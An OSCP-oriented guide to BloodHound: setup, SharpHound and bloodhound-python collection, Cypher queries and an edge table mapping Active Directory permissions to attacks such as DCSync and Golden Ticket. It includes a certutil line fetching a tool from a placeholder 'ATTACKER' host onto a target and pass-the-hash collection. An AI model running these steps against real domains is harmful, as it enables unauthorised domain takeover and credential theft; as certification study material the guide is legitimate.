# BloodHound Setup & Query Guide

> Visual AD attack-path mapping — essential for OSCP AD chains.

---

## Installation

### Neo4j + BloodHound (Kali)

```bash
# Install Neo4j (BloodHound's graph database)
sudo apt update && sudo apt install -y neo4j bloodhound

# Start Neo4j (first time — change default password)
sudo neo4j console
# Browse to http://localhost:7474
# Login: neo4j / neo4j → change password to: bloodhound

# Launch BloodHound GUI
bloodhound
# Login: neo4j / bloodhound (your new password)
```

### BloodHound Community Edition (Docker)

```bash
# Newer version with web UI
curl -L https://ghst.ly/getbhce | docker compose -f - up
# Access at https://localhost:8080
```

---

## Data Collection

### SharpHound (from Windows target)

```powershell
# Download SharpHound to target
certutil -urlcache -f http://ATTACKER/SharpHound.exe C:\Temp\SharpHound.exe

# Collect all data
.\SharpHound.exe -c All --zipfilename loot.zip

# Stealth collection (fewer queries, less noise)
.\SharpHound.exe -c DCOnly --zipfilename loot.zip

# PowerShell version
Import-Module .\SharpHound.ps1
Invoke-BloodHound -CollectionMethod All -OutputDirectory C:\Temp
```

### bloodhound-python (from Linux — remote collection)

```bash
# Install
pip3 install bloodhound

# Collect with password
bloodhound-python -d domain.local -u user -p 'Pass123' -ns 10.10.10.1 -c all

# Collect with NTLM hash
bloodhound-python -d domain.local -u user --hashes :NTLM_HASH -ns 10.10.10.1 -c all

# Specify collection methods
bloodhound-python -d domain.local -u user -p 'Pass' -ns 10.10.10.1 -c group,localadmin,session,trusts,acl

# Output goes to current directory as JSON files
# Compress for import:
zip bloodhound_data.zip *.json
```

---

## Importing Data

1. Open BloodHound GUI
2. Click the **Upload** button (up arrow icon, top right)
3. Select the `.zip` file from SharpHound or the JSON files from bloodhound-python
4. Wait for import to complete (check "DB Info" tab for node counts)

---

## Essential Pre-Built Queries

Access from the **Analysis** tab (three-bar menu):

| # | Query | When to Use |
|---|-------|------------|
| 1 | Find all Domain Admins | Always — know your target |
| 2 | Shortest Paths to Domain Admins from Owned Principals | After marking owned nodes — THE key query |
| 3 | Find Computers where Domain Users are Local Admin | Quick wins — any user is local admin? |
| 4 | Shortest Paths to Domain Admins from Kerberoastable Users | Kerberoast targets with DA path |
| 5 | Find Principals with DCSync Rights | Who can DCSync already? |
| 6 | Shortest Paths to High Value Targets | Alternative to #2 |
| 7 | Find AS-REP Roastable Users | Low-effort credential attacks |
| 8 | Find Computers with Unsupported Operating Systems | Likely unpatched targets |
| 9 | Shortest Paths from Domain Users to High Value Targets | What can any domain user reach? |

---

## Custom Cypher Queries

Enter these in the **Raw Query** bar at the bottom of BloodHound:

```cypher
// All Kerberoastable users
MATCH (u:User) WHERE u.hasspn=true RETURN u.name, u.serviceprincipalnames

// AS-REP Roastable users
MATCH (u:User {dontreqpreauth: true}) RETURN u.name

// Users with DCSync rights
MATCH (u)-[:MemberOf*1..]->(g:Group)-[r:GetChanges|GetChangesAll]->(d:Domain)
RETURN u.name, d.name

// Computers with unconstrained delegation
MATCH (c:Computer {unconstraineddelegation: true})
WHERE NOT c.name CONTAINS 'DC'
RETURN c.name

// Find all GPO controllers
MATCH (u)-[r:GenericAll|GenericWrite|WriteOwner|WriteDacl]->(g:GPO)
RETURN u.name, g.name, type(r)

// Users that can RDP
MATCH (u:User)-[:CanRDP]->(c:Computer)
RETURN u.name, c.name

// Shortest path from owned to DA (after marking owned)
MATCH p=shortestPath((n {owned: true})-[*1..]->(m:Group {name:'DOMAIN ADMINS@DOMAIN.LOCAL'}))
RETURN p

// Find path through specific user
MATCH p=shortestPath((a:User {name:'USER@DOMAIN.LOCAL'})-[*1..]->(b:Group {name:'DOMAIN ADMINS@DOMAIN.LOCAL'}))
RETURN p

// All local admins on a specific computer
MATCH (c:Computer {name: 'TARGET.DOMAIN.LOCAL'})<-[:AdminTo]-(u)
RETURN u.name

// Find users who have sessions on computers where you are admin
MATCH (u1:User {owned:true})-[:AdminTo]->(c:Computer)<-[:HasSession]-(u2:User)
RETURN u2.name, c.name
```

---

## Marking Owned / High-Value Nodes

**Critical workflow for OSCP:**

1. **Mark your initial user as Owned:**
   - Right-click user node → "Mark User as Owned"
   - Or search for user → click → toggle "Owned" in node info

2. **After compromising new users/computers:**
   - Mark each one as Owned
   - Re-run "Shortest Paths from Owned Principals" query

3. **Mark High Value Targets:**
   - Right-click → "Mark as High Value"
   - Useful for: SQL servers, file servers, specific targets in exam scope

---

## Edge (Relationship) Types Reference

| Edge | Meaning | Exploitability |
|------|---------|---------------|
| `MemberOf` | Group membership | Inherits permissions |
| `AdminTo` | Local admin on computer | Full control |
| `HasSession` | User logged into computer | Dump creds from memory |
| `GenericAll` | Full control over object | Reset password, Kerberoast, etc. |
| `GenericWrite` | Modify attributes | Set SPN, disable preauth |
| `WriteOwner` | Change object owner | Take ownership → GenericAll |
| `WriteDacl` | Modify ACL | Grant self GenericAll |
| `ForceChangePassword` | Reset password without knowing current | Direct account takeover |
| `AddMember` | Add user to group | Add self to privileged group |
| `GetChanges` + `GetChangesAll` | DCSync rights | Dump all domain hashes |
| `AllowedToDelegate` | Constrained delegation | Impersonate users to target service |
| `CanRDP` | Remote Desktop access | Interactive logon |
| `CanPSRemote` | WinRM/PSRemote access | PowerShell remoting |
| `SQLAdmin` | SQL Server sysadmin | Command execution via xp_cmdshell |

---

## Workflow Summary for OSCP

```
1. Collect    → SharpHound.exe -c All (from Windows) 
                OR bloodhound-python -c all (from Linux)
2. Import     → Upload ZIP to BloodHound GUI
3. Mark Owned → Right-click compromised users/computers
4. Analyse    → Run "Shortest Paths to DA from Owned"
5. Attack     → Follow the path (Kerberoast, ACL abuse, lateral move)
6. Repeat     → Mark newly compromised nodes → re-query paths
7. Win        → DCSync / Golden Ticket from Domain Controller
```

---

**← Back to [17-active-directory-attacks/README.md](../README.md)**
